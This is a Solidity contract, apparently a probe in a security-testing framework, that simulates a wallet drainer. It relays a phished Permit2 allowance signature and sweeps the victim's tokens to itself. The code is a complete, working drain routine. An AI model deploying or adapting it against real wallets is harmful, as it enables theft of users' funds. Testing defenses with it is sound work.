// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {IProbe} from "../core/IProbe.sol";

/// @dev minimal self-contained view of the Permit2 AllowanceTransfer ABI this probe calls. The
///      struct field layout matches canonical Uniswap Permit2 exactly (that is what makes the
///      relayed signature verify); the probe stays generic over any Permit2-ABI contract.
interface IPermit2Allowance {
    struct PermitDetails {
        address token;
        uint160 amount;
        uint48 expiration;
        uint48 nonce;
    }

    struct PermitSingle {
        PermitDetails details;
        address spender;
        uint256 sigDeadline;
    }

    function permit(address owner, PermitSingle memory permitSingle, bytes calldata signature) external;
    function transferFrom(address from, address to, uint160 amount, address token) external;
}

interface IERC20Bal {
    function balanceOf(address) external view returns (uint256);
}

/// @title Permit2AllowanceProbe - relay a phished Permit2 AllowanceTransfer signature and sweep
/// @notice A2 (signature class), Permit2 AllowanceTransfer path. A victim who has already approved
///         the Permit2 contract on a token (the normal Permit2 UX) is phished into signing a
///         `PermitSingle` that names the drainer as `spender`. The drainer relays it via
///         `Permit2.permit(owner, permitSingle, sig)` and then pulls the tokens with
///         `Permit2.transferFrom(owner, drainer, amount, token)`.
///
///         Parameterized only by the captured artifact (permit2 address, token, amount,
///         expiration, nonce, sigDeadline, signature); the signed `spender` is this probe's own
///         address. Never reverts on a blocked attempt: a canonical Permit2 that rejects the
///         signature leaves the probe silent and the loss oracle sees no gain -> SAFE.
contract Permit2AllowanceProbe is IProbe {
    address public immutable permit2;
    address public immutable token;
    uint160 public immutable amount;
    uint48 public immutable expiration;
    uint48 public immutable nonce;
    uint256 public immutable sigDeadline;
    bytes internal sig;

    constructor(
        address permit2_,
        address token_,
        uint160 amount_,
        uint48 expiration_,
        uint48 nonce_,
        uint256 sigDeadline_,
        bytes memory sig_
    ) {
        permit2 = permit2_;
        token = token_;
        amount = amount_;
        expiration = expiration_;
        nonce = nonce_;
        sigDeadline = sigDeadline_;
        sig = sig_;
    }

    function id() external pure returns (string memory) {
        return "permit.permit2-allowance";
    }

    function attempt(address subject) external returns (bool drained) {
        uint256 beforeSelf = IERC20Bal(token).balanceOf(address(this));
        IPermit2Allowance.PermitSingle memory ps = IPermit2Allowance.PermitSingle({
            details: IPermit2Allowance.PermitDetails({
                token: token,
                amount: amount,
                expiration: expiration,
                nonce: nonce
            }),
            spender: address(this),
            sigDeadline: sigDeadline
        });
        // (1) relay the captured allowance permit (grants THIS probe a Permit2 allowance).
        try IPermit2Allowance(permit2).permit(subject, ps, sig) {} catch {}
        // (2) pull via the Permit2 allowance as the signed spender.
        try IPermit2Allowance(permit2).transferFrom(subject, address(this), amount, token) {} catch {}
        drained = IERC20Bal(token).balanceOf(address(this)) > beforeSelf;
    }
}
